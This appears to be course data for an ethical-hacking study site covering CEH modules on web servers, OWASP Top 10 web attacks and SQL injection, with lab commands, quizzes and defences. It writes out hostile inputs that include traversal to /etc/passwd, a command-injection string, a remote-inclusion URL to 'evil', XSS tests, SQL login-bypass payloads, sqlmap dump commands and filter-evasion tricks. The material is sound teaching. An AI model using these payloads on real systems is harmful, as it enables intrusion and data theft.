ATLAS.section({
  id: 'cehC', code: 'LINE 4', color: 'blue', title: 'Web hacking', short: 'CEH 13-15 · Web',
  blurb: 'CEH modules 13-15: web servers, web applications (OWASP Top 10) and SQL injection. The skills most VAPT jobs test.',
  lessons: [
  {
    id: 'm13', title: 'Hacking web servers', tag: 'M13', level: 'Core', time: '15 min', mock: 'vapt',
    blocks: [
      { type: 'lead', text: 'A web server is a **shop building**; the web application is **the shop inside**. Web server hacking attacks the building itself: old software, unlocked back rooms (admin panels), default keys and visible blueprints (directory listings).' },
      { type: 'cards', title: 'The building blocks', items: [['🌐', 'Web servers', 'Apache, Nginx, Microsoft IIS, LiteSpeed, Tomcat.'], ['🧠', 'App languages', 'PHP, Java, Python, Node.js, .NET.'], ['🗄', 'Database', 'MySQL, PostgreSQL, MS SQL, MongoDB.'], ['🪞', 'In front', 'Load balancer, CDN, WAF, reverse proxy.']] },
      { type: 'table', title: 'Common web server attacks', head: ['Attack', 'What happens', 'Example'], rows: [
        ['Misconfiguration', 'Default pages, debug on, directory listing, default creds', 'Tomcat manager with tomcat/tomcat'],
        ['Directory traversal', '`../` escapes the web folder to read system files', '`/download?file=../../../../etc/passwd` (Apache CVE-2021-41773)'],
        ['Unpatched software', 'Known CVEs with public exploits', 'Apache Struts CVE-2017-5638 behind the Equifax breach'],
        ['Web defacement', 'Attacker changes the homepage', 'Hacktivist messages'],
        ['HTTP response splitting / header injection', 'Injected newlines create fake headers', 'Cache poisoning'],
        ['DoS on the server', 'Slowloris, huge requests', 'See M10'],
        ['Brute-forcing admin / SSH / FTP', 'Guess credentials', 'Hydra']
      ] },
      { type: 'term', title: 'Web server recon in the lab', lines: [
        ['curl -I http://192.168.56.101', 'HTTP/1.1 200 OK\nServer: Apache/2.2.8 (Ubuntu) DAV/2\nX-Powered-By: PHP/5.2.4', 'Headers reveal versions: both are very old.'],
        ['whatweb http://192.168.56.101', 'Apache[2.2.8], PHP[5.2.4], Title[Metasploitable2]', 'Fingerprint the tech stack.'],
        ['nikto -h http://192.168.56.101', '+ /phpinfo.php: Output from the phpinfo() function was found.\n+ /test/: Directory indexing found.', 'Quick list of dangerous files and settings.'],
        ['gobuster dir -u http://192.168.56.101 -w /usr/share/wordlists/dirb/common.txt', '/phpMyAdmin (Status: 200)\n/dav (Status: 200)', 'Brute-force hidden folders.']
      ] },
      { type: 'tools', items: [['Nikto', 'Web server vulnerability scanner.', ''], ['Gobuster / ffuf / dirsearch', 'Find hidden directories and files.', 'ffuf -u http://t/FUZZ -w common.txt'], ['WhatWeb / Wappalyzer', 'Identify technologies.', ''], ['Metasploit', 'Exploit framework with modules for known server CVEs.', 'msfconsole'], ['Nmap http-* scripts', '`http-enum`, `http-methods`, `http-title`.', 'nmap --script http-enum -p80 t']] },
      { type: 'defend', items: ['Patch the server and frameworks; remove version banners.', 'Disable directory listing, debug pages, unused methods (PUT, TRACE).', 'Change default credentials; restrict admin panels by IP or VPN.', 'Run the server as a low-privilege user; WAF in front; file integrity monitoring.'] },
      { type: 'exam', items: ['`../` = directory traversal; `%2e%2e%2f` is its URL-encoded form.', 'Banner grabbing tells the server version: `nc target 80` then `HEAD / HTTP/1.0`.'] }
    ],
    quiz: [
      { q: '`?file=../../../../etc/passwd` is…', o: ['SQL injection', 'Directory traversal', 'XSS', 'CSRF'], a: 1, why: 'It climbs out of the web root to read a system file.' },
      { q: 'Which tool brute-forces hidden web folders?', o: ['Gobuster', 'Hashcat', 'Wireshark', 'Maltego'], a: 0, why: 'Gobuster/ffuf/dirsearch use wordlists of common paths.' }
    ]
  },
  {
    id: 'm14', title: 'Hacking web applications', tag: 'M14', level: 'Advanced', time: '25 min', mock: 'vapt',
    blocks: [
      { type: 'lead', text: 'A web app is a **conversation**: your browser asks (request), the server answers (response). Almost every web bug is the server **trusting what the user sends** too much: the name field, the price, the user ID, the file name.' },
      { type: 'term', title: 'Anatomy of a request (what Burp shows you)', host: 'Burp · Repeater', lines: [
        ['POST /api/cart/checkout HTTP/2', 'Host: shop.lab\nCookie: session=8f2c...\nContent-Type: application/json\n\n{"item_id": 42, "qty": 1, "price": 49999}', 'Try changing `price` to 1. If the order goes through, the server trusted the client: a business logic flaw.']
      ] },
      { type: 'table', title: 'OWASP Top 10 (2021) with a one-line example each', head: ['#', 'Risk', 'Plain example'], rows: [
        ['A01', 'Broken Access Control', 'Change `/invoice?id=1001` to `1002` and see someone else\'s invoice (IDOR)'],
        ['A02', 'Cryptographic Failures', 'Passwords stored in MD5, site on plain HTTP'],
        ['A03', 'Injection', 'SQL injection, command injection, XSS'],
        ['A04', 'Insecure Design', 'Password reset that only asks for your birthday'],
        ['A05', 'Security Misconfiguration', 'Debug mode on, default admin password, open S3 bucket'],
        ['A06', 'Vulnerable & Outdated Components', 'Old jQuery, Log4j, WordPress plugin with a known CVE'],
        ['A07', 'Identification & Authentication Failures', 'No lockout, no MFA, session never expires'],
        ['A08', 'Software & Data Integrity Failures', 'Auto-update without signature checks, insecure deserialization'],
        ['A09', 'Security Logging & Monitoring Failures', 'Breach unnoticed for months'],
        ['A10', 'Server-Side Request Forgery (SSRF)', 'App fetches a URL you give it, so you point it at `169.254.169.254` (cloud metadata)']
      ] },
      { type: 'note', text: 'OWASP published a **2025 update**: new entries for **Software Supply Chain Failures** and **Mishandling of Exceptional Conditions**, and SSRF folded into Broken Access Control. Interviewers may ask about either list; know 2021 well and mention the 2025 changes. See the "What\'s new" line for more.' },
      { type: 'cards', title: 'Big attacks explained simply', items: [
        ['💉', 'XSS (Cross-site scripting)', 'Your input becomes JavaScript in someone else\'s browser. Reflected (in a link), Stored (saved in a comment), DOM-based. Test: `<script>alert(1)</script>` or `<img src=x onerror=alert(1)>`.'],
        ['🎭', 'CSRF', 'A malicious page makes your logged-in browser send a request you didn\'t intend (e.g. change email). Fix: anti-CSRF tokens, SameSite cookies.'],
        ['🔢', 'IDOR', 'Changing an ID in the URL/API returns another user\'s data. The #1 bug bounty finding.'],
        ['🖥', 'Command injection', 'Input passed to the OS shell: `8.8.8.8; cat /etc/passwd` in a ping tool.'],
        ['📂', 'File upload', 'Upload `shell.php` as a profile picture, then visit it to run commands.'],
        ['📄', 'LFI / RFI', 'Local/Remote File Inclusion: `?page=../../etc/passwd` or `?page=http://evil/shell.txt`.'],
        ['🌍', 'SSRF', 'Make the server fetch internal URLs for you, e.g. cloud metadata or admin pages.'],
        ['📦', 'XXE', 'Malicious XML reads server files via external entities.'],
        ['🔑', 'JWT attacks', 'Tokens with `alg: none` or weak secrets can be forged.']
      ] },
      { type: 'steps', title: 'Web app pentest methodology', items: [['Map the app', 'Click everything with Burp proxy on; note every input'], ['Find tech', 'Wappalyzer, headers, JS files'], ['Test auth & sessions', 'Lockout, reset flow, cookie flags'], ['Test access control', 'Swap IDs, roles, methods'], ['Test inputs', 'Injection, XSS, upload, SSRF'], ['Business logic', 'Prices, coupons, race conditions'], ['Report', 'Proof + impact + fix']] },
      { type: 'tools', items: [['Burp Suite', 'Proxy, Repeater, Intruder, Decoder. The #1 web pentest tool. You know it.', ''], ['OWASP ZAP', 'Free scanner and proxy.', ''], ['sqlmap', 'Automates SQL injection (next lesson).', ''], ['ffuf', 'Fast fuzzing of paths, parameters, subdomains.', 'ffuf -u https://t/api/user?id=FUZZ -w ids.txt'], ['Nuclei', 'Template scanner for known issues.', ''], ['XSStrike / Dalfox', 'XSS discovery helpers.', '']] },
      { type: 'defend', items: ['Validate input on the server, encode output (stops XSS).', 'Check authorisation on every request, server-side (stops IDOR).', 'Parameterised queries; least-privilege DB accounts.', 'Content-Security-Policy, secure cookie flags, CSRF tokens.', 'Dependency scanning (Dependabot, Snyk), WAF, logging + alerting.'] },
      { type: 'exam', items: ['Stored XSS is the most dangerous XSS (hits every visitor).', 'CSRF abuses the victim\'s existing session; XSS runs attacker script.', 'Same-Origin Policy = scripts from one origin can\'t read another\'s data.'] }
    ],
    quiz: [
      { q: 'Changing `/api/orders/1041` to `/1042` shows another customer\'s order. This is…', o: ['XSS', 'IDOR / broken access control', 'CSRF', 'DoS'], a: 1, why: 'Missing ownership check on an object reference.' },
      { q: 'Which defence stops XSS?', o: ['Output encoding + CSP', 'Longer passwords', 'Port blocking', 'Rate limiting'], a: 0, why: 'Encode user data when it is displayed; CSP limits which scripts can run.' },
      { q: 'An app fetches `http://169.254.169.254/` because you gave it that URL. This is…', o: ['SSRF', 'LFI', 'XXE', 'Clickjacking'], a: 0, why: 'Server-Side Request Forgery, often used to steal cloud credentials.' }
    ]
  },
  {
    id: 'm15', title: 'SQL injection', tag: 'M15', level: 'Advanced', time: '20 min', mock: 'vapt',
    blocks: [
      { type: 'lead', text: 'A website asks its database questions in a language called **SQL**. If it glues your typing straight into the question, you can **finish its sentence for it**: "Show me the user named sandeep… *or anyone at all*".' },
      { type: 'widget', name: 'sqli' },
      { type: 'table', title: 'The payloads from your notes, explained', k: 'Module 15 HACK.txt', head: ['Payload', 'Why it works'], rows: [
        ["`' or 1=1--`", 'Closes the quote, adds an always-true condition, comments out the rest'],
        ["`' or 'a'='a`", 'Same idea, balanced quotes so no comment is needed'],
        ["`') or ('a'='a`", 'For queries that wrap input in brackets'],
        ["`\" or \"\"=\"`", 'For apps that use double quotes'],
        ["`admin'--`", 'Logs in as admin by deleting the password check'],
        ["`' or 0=0 #`", '`#` is the comment symbol in MySQL']
      ] },
      { type: 'note', warn: true, text: 'Your notes also listed real websites found with Google dorks like `inurl:adminlogin.asp`. Trying payloads on sites you don\'t own is illegal, even if they are weak. Practise on DVWA, PortSwigger Academy and TryHackMe instead.' },
      { type: 'cards', title: 'Types of SQL injection', items: [
        ['📣', 'In-band: error-based', 'Database errors on the page leak table names and versions.'],
        ['➕', 'In-band: UNION-based', 'Add `UNION SELECT username, password FROM users` to show other tables in the page.'],
        ['🙈', 'Blind: boolean', 'Page changes slightly for true vs false: `AND 1=1` vs `AND 1=2`.'],
        ['⏱', 'Blind: time-based', '`AND SLEEP(5)`: if the page takes 5 seconds, it\'s injectable.'],
        ['📡', 'Out-of-band', 'Database sends data to your server via DNS/HTTP.'],
        ['🕰', 'Second-order', 'Payload is stored now and fires later in a different query.']
      ] },
      { type: 'term', title: 'sqlmap on DVWA (lab)', lines: [
        ['sqlmap -u "http://dvwa.lab/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="PHPSESSID=abc; security=low" --batch --dbs', 'available databases [2]:\n[*] dvwa\n[*] information_schema', 'Finds the injection and lists databases.'],
        ['sqlmap ... -D dvwa -T users --dump', '| admin | 5f4dcc3b5aa765d61d8327deb882cf99 |', 'Dumps the table. That hash is MD5("password").']
      ] },
      { type: 'steps', title: 'How a tester finds SQLi manually', items: [['Add a quote', "`id=1'` → error? Interesting."], ['Balance it', "`id=1''` or `id=1'--` → page normal again?"], ['True vs false', '`AND 1=1` vs `AND 1=2`'], ['Count columns', '`ORDER BY 1,2,3…` until error'], ['UNION extract', '`UNION SELECT 1,version(),3`']] },
      { type: 'story', title: 'TalkTalk, 2015', text: 'Teenagers used basic SQL injection on an old web page of UK telecom TalkTalk and stole data on ~157,000 customers. The company was fined £400,000 and lost over 100,000 customers. A decades-old bug, still devastating.' },
      { type: 'defend', items: ['**Prepared statements / parameterised queries** (the real fix).', 'Stored procedures and ORMs used safely.', 'Input allow-lists (e.g. ID must be a number).', 'Least-privilege DB user (no DROP, no file access).', 'Hide detailed errors from users; WAF as an extra layer.'] },
      { type: 'exam', items: ['`--` comment (MS SQL, MySQL needs a space after), `#` (MySQL), `/* */` (inline).', 'Evasion: case changes `SeLeCt`, URL/hex encoding, inline comments `UN/**/ION`.', 'WAITFOR DELAY \'0:0:5\' = time-based on MS SQL; SLEEP(5) = MySQL.'] }
    ],
    quiz: [
      { q: 'The best defence against SQL injection is…', o: ['Hiding error messages', 'Parameterised queries', 'A firewall', 'Base64 encoding input'], a: 1, why: 'The query structure is fixed, input is always data.' },
      { q: 'The page loads 5 seconds slower when you add `AND SLEEP(5)`. Type?', o: ['Error-based', 'UNION-based', 'Time-based blind', 'Out-of-band'], a: 2, why: 'You infer truth from delay.' }
    ]
  }
  ]
});
